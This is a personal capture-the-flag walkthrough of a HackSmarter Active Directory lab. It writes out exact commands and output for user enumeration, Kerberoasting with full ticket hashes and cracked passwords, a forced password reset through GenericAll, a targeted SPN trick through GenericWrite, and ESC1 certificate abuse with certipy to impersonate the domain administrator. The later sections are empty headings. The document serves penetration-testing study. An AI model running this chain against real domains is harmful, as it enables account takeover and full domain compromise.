# Attacktive Directory
- Platform:  HACKSMARTER
- Link: 
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


%%
DOMAIN=hacksmarter.local
IP=10.1.206.165
USER=faraday
PASS=hacksmarter123
%%

#### Starting Credentials

```
faraday:hacksmarter123
```
## Enumeration 

#### Users emulate

```
 nxc smb "$IP" -u "$USER" -p "$PASS" --users 
SMB         10.1.206.165    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                         
SMB         10.1.206.165    445    DC01             [+] hacksmarter.local\faraday:hacksmarter123 
SMB         10.1.206.165    445    DC01             [-] Neo4J does not seem to be available on bolt://127.0.0.1:7687.
SMB         10.1.206.165    445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                                                                                                                                                                             
SMB         10.1.206.165    445    DC01             Administrator                 2025-09-18 22:40:20 0       Built-in account for administering the computer/domain                                                                                                                                                    
SMB         10.1.206.165    445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain                                                                                                                                                  
SMB         10.1.206.165    445    DC01             krbtgt                        2025-09-21 02:51:44 0       Key Distribution Center Service Account 
SMB         10.1.206.165    445    DC01             Goro                          2025-09-21 15:00:31 0       Loyal to a fault 
SMB         10.1.206.165    445    DC01             alt.svc                       2025-09-21 15:07:42 0       Trapped for eternity 
SMB         10.1.206.165    445    DC01             Yorinobu                      2025-09-21 15:12:44 0        
SMB         10.1.206.165    445    DC01             Hanako                        2025-09-21 14:59:03 0       Waiting at embers 
SMB         10.1.206.165    445    DC01             Faraday                       2025-09-21 15:06:45 0        
SMB         10.1.206.165    445    DC01             Smasher                       2025-09-21 15:01:20 0        
SMB         10.1.206.165    445    DC01             Soulkiller.svc                2025-09-21 15:30:13 0       Certificate managment for soulkiller AI 
SMB         10.1.206.165    445    DC01             Hellman                       2025-09-21 15:04:19 0        
SMB         10.1.206.165    445    DC01             kei.svc                       2025-09-21 15:05:16 0       Trapped for eternity 
SMB         10.1.206.165    445    DC01             Silverhand.svc                2025-09-21 15:03:10 0       Trapped for eternity 
SMB         10.1.206.165    445    DC01             Oda                           2025-09-21 15:02:14 0        
SMB         10.1.206.165    445    DC01             the_emperor                   2025-11-06 17:19:03 0        
SMB         10.1.206.165    445    DC01             [*] Enumerated 15 local users: HACKSMARTER

```

#### Kerbroasting

![](assets/Pasted%20image%2020270101155331.png)

```
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request                      
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName            Name     MemberOf  PasswordLastSet             LastLogon  Delegation 
------------------------------  -------  --------  --------------------------  ---------  ----------
AI/blackwall.hacksmarter.local  alt.svc            2025-09-21 23:07:42.894050  <never>               



[-] CCache file is not found. Skipping...
$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$a2887d245000d8a9b2827d54fcb1d877$ee0bfaabfdf05f254a08e5e8581b59e6bdb4803d87cee2107e06e3b377aaf5d602f1ce5355f002d8c23403cbe57455a186c22c1524a94964d4b25bf877bfef9fdd7eba5a68c2d7c77e36f432d189a25c171b32f8ffb40c22ab543d809ec3211b6b832d225d46f6d145404c8f41c16d6db3e67a2e448aa93184dd019b9a992935a9aeb3ef30153540a11dc069adaef1a4c0c9b6dbbdae8daf79cdd6bff28009e0af9da7ef45e53155615dcbbfd5b524d43201c42f8e9169a1555fc95c3e6e6b86c2051fa2acba7aafa769a1ceece8992a6715ccb82d8b4398a88bb2010e9a32f59cce89ec8eca21e32b6c2ec6370b5e53d6356728354a21dc90c2f195c0b0c98c613446a1b9028bded876f1550d057429653ab7b90fd1eacf5680e21da20073f536fb6ccec9a042fef22c1da54ac1c2a0bde73ed86ffcb895770484342b30cf263b679c2711ce6048e24b32c83d5c886d1d715e4ffad746b8ba4b60c04a16d9fd220951b19672dc662ec041fef5e454c0733636ec957f1b301b46f8e1abc3f7ac271cc67ab06b91142d7d11469c4b5d89852a67357247e086dc0eefbc4ce36f7528e2e1e4023471ac66a4a5b9818acbcfc0e5cdb67ea2f7710ef194e9d3c3a13fcfad8a90c48c3dbdbde280eeb27d7cb00ac18a762e45445707df2527af15e5b10af606ee1998e0fbd44060b48e874c77166886fbb7b4906c7eed603fa2a46af7acffa718007280dee232641e0b83453a4b929542609867626b374bac7df548cdcc01b8e918368a29ec58439377813d1aea3f30d174b8b4ff0f4e9692b75a57e85cbff807227a2db0b80f6dbb2405a8097d7e4503573d9fd552510497e08e4591d782aae905e810708861977881527c8d463b17a3b86fb21fb7521d7af83a9e8ec1406a532f53d48a1e93fde8b969a018934afb9bd2bd176f76be93376ba92768a077587851464d9290039fa07e3b0eed0105c834e2b9f1ebff8c47f7bdc9a9b65d3b1a4fb94a31f59aebf97700ea3407bccddc4cef58e50690c7d1765b11f2f325b04c0346a5697a0f941c8e5f42c9d1497271bc4949fd6c2ddf42a1a508e7e1489e1cfaa02f260ddf4aef82dd69fbf56f0f0bb933d9b233920d8eec39bbca37df424801dbf5e692e28e63aeaef7142948eafc66fe1c02aa7246e1eebe164bb5d047273ef531437475eea7b406d81d0f163e748536748c36242729e2c4548ecc2b76fe059077d7311aa09d37b5d427688d218df5bcce34740e0c4c835c788d3d7696b1e668c40508e9f605abe5ac08416f161661ecdd68d5498830030612eb08e4171e44d46d3f689455bd2d86959eba0a4a5825255790aba73b75ded9d680593e6e86d8e6f55d57a630c2aa960cae249a1904eb314d8d66149793a26118c1cb33df26207f05f930c8107a61fdbfd46f17a2d5a1aa2432d4c631fff9b2416f79aa15562e7a62a1702c16d6161f4889d50588e301291e7e9ce6b0999c4a1e8fad289c66f89797c7bb8c64b1e4766a399bd8505ee28fb1e82f38

```

```
alt.svc:babygirl1
```


### GenericAll
![](assets/Pasted%20image%2020270101160354.png)

%%
DOMAIN=hacksmarter.local
IP=10.1.206.165
USER=alt.svc
PASS=babygirl1
TUSER=YORINOBU
%%

#### Change password
```
kali㉿kali)-[~/git/oscp-walkthroughs/AD/Arasaka]
└─$ DOMAIN=hacksmarter.local
IP=10.1.206.165
USER=alt.svc
PASS=babygirl1
TUSER=YORINOBU
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Arasaka]
└─$ nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER" NEWPASS=NewPass123!
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.1.206.165    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.206.165    445    DC01             [+] hacksmarter.local\alt.svc:babygirl1 
SMB         10.1.206.165    445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
CHANGE-P... 10.1.206.165    445    DC01             [+] Successfully changed password for YORINOBU
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Arasaka]
└─$ 

```

%%
DOMAIN=hacksmarter.local
IP=10.1.206.165
USER=YORINOBU
PASS=NewPass123!
TUSER=SOULKILLER.SVC
%%

#### GenericWrite

![](assets/Pasted%20image%2020270101160903.png)

####  Exploit GenericWrite 

```
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request -outputfile kerb.txt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName            Name            MemberOf  PasswordLastSet             LastLogon  Delegation 
------------------------------  --------------  --------  --------------------------  ---------  ----------
AI/blackwall.hacksmarter.local  alt.svc                   2025-09-21 23:07:42.894050  <never>               
fake/spn.$DOMAIN                Soulkiller.svc            2025-09-21 23:30:13.900225  <never>               



[-] CCache file is not found. Skipping...

```


#### Kerbroasting again
```
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request -outputfile kerb.txt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName            Name            MemberOf  PasswordLastSet             LastLogon  Delegation 
------------------------------  --------------  --------  --------------------------  ---------  ----------
AI/blackwall.hacksmarter.local  alt.svc                   2025-09-21 23:07:42.894050  <never>               
fake/spn.$DOMAIN                Soulkiller.svc            2025-09-21 23:30:13.900225  <never>        
```

#### Crack again

```
$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$7b1337ab0de52be885435124ae0dcbf8$0d62acbd5dc394bcdc3d09066633ff2c30c572ed05d442615f3d80448d060d619055996bdb4e2d1af1ccca8c2d073d80310440537a6db18c24b5d2df455d5ff102e24c4c4226e03730c22b905699a4bf86258e9dc543580842c2105d7b00ee4b1386c3fc3dcc47b995c200dcf50c0c6d804f014da518d1a800105f48385d7e33b3037b5bb12f90b3b83283cdd93c7d4e0b607a6adf874ed99c644250899a36e401d2f0e5837a125fa5704317be5f0e679251fcddc8b2c219f71d63a0570f1accd477d7424e0a761977e2d0e088f182a24b8ba2670c4e9ae8f7d5f54f3526e4f6ef71332c4af51788e653f5fcfccb7c5e5f9c450eabba8763e19a295283b470bfe11b551120ee8d92199e4dda91d37d54e5799f4b4c187891d71dd6bf47c1413e782d6156e8cc31a2b3fb12e6be09943c117b0ad4f92da8155e07cbffcd863371cb8b57c5f208dde266330c04b3e2069ba0bcf3d2e7babcdd2ba8d119e4173c98348d3d3210d2d8afe0cf9cfabb2407374f48ad124dfb07db3ecf576ca323af9e6e7e6a9f818312ec13cce7b0b91e4f51ae1d97e9188983c4de813fdbc9a7564782dee453d88f1ae7beb2b691f91ae151f428c6280cbbaf19e05f20bfb225a6ae0124caebb43bae61c1ebf9ae0e0521b3b49a9c6f4f59303d1f78dd7bb117ca82b9eddb8c07791d15301f6af65e85d88a40e03831917fd394faba485412013381403fe635ee22f03b64f82b0eee30e4f81b14c7482fbc2f1bab58b72c030f5ad577628ecba63b6126c5bcdfd6a1795f53b9dd57768559090aa8daa4bd22f1d1351071c7cace00d45c20edd8c20e5baab41dd5a17ef0cb30bd7d388681c22054fa67d1df3adebc756918c14d0218354dcc4837a1d546adf13a38ca51791c01b5a1df2f9bc33a896655a8675129a038615a98a37911a1e90e785428aa22b126db6dd80adefbffc6746d42f305d41738e4226e4ba68acbb2a1b621bf0cac75a10b0171f135da7af43d2e538832e7112acb8df094bba4fdb2ee2c7b0ecc9d1dc06f98b2ad7323cfd9f18824267d2bbf445b062e7366d919ef204ab3c64731a9363ab6dcbe4b4b5badea104f2e44844f706d5935832ac449da7b371f014155562ad3a4da643a15a28d9df98b28034a29dac4667d5dd6433dc928f08548ae9ec83036e8dd4fdbd5d86ec94e0162a92903af2eb14c891fa9dcf8e27ff123e0a2a9c206c5d2c7bbcd90f993c3a18dd92960bc90cecd6af698a95c12723e48ad0d727a68306c4d03800b3464b912532ec8576cd085b265cfa742975174aad0d7c7d443a3ca8d8ca1fc679c215938bf1017b718826366c6dfc7b74d153312938423ffed91201f16e80ca093aaf58ca01decf4cf6e06d2948561b6d89bcb8ec98265ac45000f431d18f54f7548ddebf5c76d5fdd330a25c1154ccddb6ee83adfd4eb470f4539e2e12421d36cdfbb92ea5dfd358616fb5a1fcf653382ac7ef7a509add644cc0cf40aa071788c4765eace628ffa451668c65cfd695cc3cbf58a9f4f9836cc451d2d045dc54a1cff3414c31f90f60ac3d35aef:MYpassword123#
```


%%
DOMAIN=hacksmarter.local
IP=10.1.206.165
USER=Soulkiller.svc
PASS='MYpassword123#'
TUSER=SOULKILLER.SVC
%%


#### Certificate emulate --- ESC1

```
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $IP -vulnerable -stdout   ## 实用

Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'hacksmarter-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'hacksmarter-DC01-CA'
[*] Checking web enrollment for CA 'hacksmarter-DC01-CA' @ 'DC01.hacksmarter.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : hacksmarter-DC01-CA
    DNS Name                            : DC01.hacksmarter.local
    Certificate Subject                 : CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local
    Certificate Serial Number           : 1DBC9F9ECF287FB04FDE66106578611F
    Certificate Validity Start          : 2025-09-21 15:32:14+00:00
    Certificate Validity End            : 2030-09-21 15:42:14+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : HACKSMARTER.LOCAL\Administrators
      Access Rights
        ManageCa                        : HACKSMARTER.LOCAL\Administrators
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        ManageCertificates              : HACKSMARTER.LOCAL\Administrators
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Enroll                          : HACKSMARTER.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : AI_Takeover
    Display Name                        : AI_Takeover
    Certificate Authorities             : hacksmarter-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-21T16:16:36+00:00
    Template Last Modified              : 2025-09-21T16:16:36+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : HACKSMARTER.LOCAL\Soulkiller.svc
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : HACKSMARTER.LOCAL\Administrator
        Full Control Principals         : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Owner Principals          : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Dacl Principals           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Property Enroll           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : HACKSMARTER.LOCAL\Soulkiller.svc
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.

```

#### Exploit 

```
certipy-ad req -u "$USER" -p "$PASS" -dc-ip "$IP" -target "dc01.hacksmarter.local" -ca "hacksmarter-DC01-CA" -template "AI_Takeover" -upn "administrator@hacksmarter.local" -sid "S-1-5-21-3154413470-3340737026-2748725799-500"
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hacksmarter.local'
[*] Certificate object SID is 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'

```
## Initial Access 

## Post Exploitation 
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 


## References